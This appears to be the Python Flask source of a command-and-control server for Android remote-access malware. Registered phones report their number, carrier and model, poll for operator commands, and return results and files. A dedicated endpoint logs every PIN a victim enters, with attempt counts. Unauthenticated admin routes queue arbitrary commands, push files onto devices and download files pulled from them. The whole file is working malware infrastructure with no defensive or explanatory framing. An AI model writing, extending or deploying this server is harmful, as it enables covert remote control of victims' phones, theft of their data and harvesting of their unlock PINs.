import os
import uuid
import time
import threading
import base64 as _b64
from flask import Flask, request, jsonify, Response, send_from_directory

app = Flask(__name__)

clients = {}
results = {}
pin_events = {}
lock = threading.Lock()


def new_client():
    return {
        "last_seen": time.time(),
        "queue": [],
        "name": "",
        "model": "",
        "android": "",
        "phone": "",
        "carrier": "",
    }


@app.after_request
def cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    resp.headers["Access-Control-Allow-Methods"] = "GET, POST, DELETE, OPTIONS"
    return resp


@app.route("/admin/send", methods=["OPTIONS"])
@app.route("/admin/clients", methods=["OPTIONS"])
@app.route("/admin/result/<x>", methods=["OPTIONS"])
@app.route("/admin/upload", methods=["OPTIONS"])
@app.route("/admin/download/<x>", methods=["OPTIONS"])
@app.route("/pin", methods=["OPTIONS"])
@app.route("/pins", methods=["OPTIONS"])
def _preflight(x=None):
    return ("", 204)


# ================= CLIENT =================

@app.route("/register", methods=["POST"])
def register():
    data = request.get_json(force=True) or {}
    cid = data.get("client_id") or str(uuid.uuid4())
    with lock:
        if cid not in clients:
            clients[cid] = new_client()
        clients[cid]["last_seen"] = time.time()
        clients[cid]["name"] = data.get("name") or cid[:8]
        clients[cid]["model"] = data.get("model") or ""
        clients[cid]["android"] = data.get("android") or ""
        clients[cid]["phone"] = data.get("phone") or ""
        clients[cid]["carrier"] = data.get("carrier") or ""
    return jsonify({"client_id": cid})


@app.route("/poll", methods=["GET"])
def poll():
    cid = request.args.get("client_id")
    with lock:
        if cid not in clients:
            return jsonify({"command": None, "error": "unknown"}), 404
        clients[cid]["last_seen"] = time.time()
        q = clients[cid]["queue"]
        cmd = q.pop(0) if q else None
    return jsonify({"command": cmd})


@app.route("/result", methods=["POST"])
def result():
    data = request.get_json(force=True) or {}
    cid = data.get("command_id")
    if cid:
        with lock:
            results[cid] = {
                "done": True,
                "type": data.get("type"),
                "data": data.get("data"),
                "err": data.get("err"),
                "filename": data.get("filename"),
            }
    return jsonify({"ok": True})


# ================= PIN =================

@app.route("/pin", methods=["POST"])
def pin_add():
    d = request.get_json(force=True) or {}
    cid = d.get("client_id")
    pin = d.get("pin")
    attempt = d.get("attempt") or 0
    if not cid or not pin:
        return jsonify({"error": "missing fields"}), 400
    with lock:
        pin_events.setdefault(cid, []).append({
            "ts": time.time(),
            "attempt": int(attempt),
            "pin": str(pin),
        })
        if len(pin_events[cid]) > 500:
            pin_events[cid].pop(0)
    return jsonify({"ok": True})


@app.route("/pins", methods=["GET"])
def pin_list():
    cid = request.args.get("client_id")
    if not cid:
        return jsonify({"error": "missing client_id"}), 400
    with lock:
        pins = list(pin_events.get(cid, []))
    return jsonify({"pins": pins})


@app.route("/pins", methods=["DELETE"])
def pin_clear():
    cid = request.args.get("client_id")
    if not cid:
        return jsonify({"error": "missing client_id"}), 400
    with lock:
        pin_events[cid] = []
    return jsonify({"ok": True})


# ================= ADMIN =================

@app.route("/admin/clients")
def admin_clients():
    with lock:
        now = time.time()
        dead = [cid for cid, c in clients.items() if now - c["last_seen"] > 60]
        for cid in dead:
            del clients[cid]
        return jsonify({
            cid: {
                "last_seen": c["last_seen"],
                "ago": round(now - c["last_seen"], 1),
                "pending": len(c["queue"]),
                "name": c.get("name", ""),
                "model": c.get("model", ""),
                "android": c.get("android", ""),
                "phone": c.get("phone", ""),
                "carrier": c.get("carrier", ""),
            }
            for cid, c in clients.items()
        })


@app.route("/admin/send", methods=["POST"])
def admin_send():
    d = request.get_json(force=True) or {}
    cid = d.get("client_id")
    cmd = d.get("cmd")
    arg = d.get("arg", "")
    if cid not in clients:
        return jsonify({"error": "unknown client"}), 404
    cmd_id = str(uuid.uuid4())
    with lock:
        clients[cid]["queue"].append({"id": cmd_id, "cmd": cmd, "arg": arg})
        results[cmd_id] = {"done": False}
    return jsonify({"command_id": cmd_id})


@app.route("/admin/result/<cmd_id>")
def admin_result(cmd_id):
    r = results.get(cmd_id)
    if not r:
        return jsonify({"error": "not found"}), 404
    return jsonify(r)


@app.route("/admin/upload", methods=["POST"])
def admin_upload():
    cid = request.form.get("client_id")
    remote = request.form.get("remote_path")
    f = request.files.get("file")
    if cid not in clients:
        return jsonify({"error": "unknown client"}), 404
    if not remote or not f:
        return jsonify({"error": "missing remote_path or file"}), 400
    data = _b64.b64encode(f.read()).decode()
    cmd_id = str(uuid.uuid4())
    with lock:
        clients[cid]["queue"].append({
            "id": cmd_id, "cmd": "upload", "arg": remote, "data": data,
        })
        results[cmd_id] = {"done": False}
    return jsonify({"command_id": cmd_id, "size": len(data)})


@app.route("/admin/download/<cmd_id>")
def admin_download(cmd_id):
    r = results.get(cmd_id)
    if not r or not r.get("done"):
        return jsonify({"error": "not done"}), 404
    b64 = r.get("data") or ""
    if not b64:
        return jsonify({"error": "empty payload"}), 400
    try:
        raw = _b64.b64decode(b64)
    except Exception:
        return jsonify({"error": "bad base64"}), 400
    fname = r.get("filename") or f"file_{cmd_id[:8]}.bin"
    return Response(raw, mimetype="application/octet-stream",
                    headers={"Content-Disposition": f'attachment; filename="{fname}"'})


# ================= PANEL =================

@app.route("/")
def panel():
    return send_from_directory(".", "panel.html")


@app.route("/health")
def health():
    return "ok", 200


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 10000)))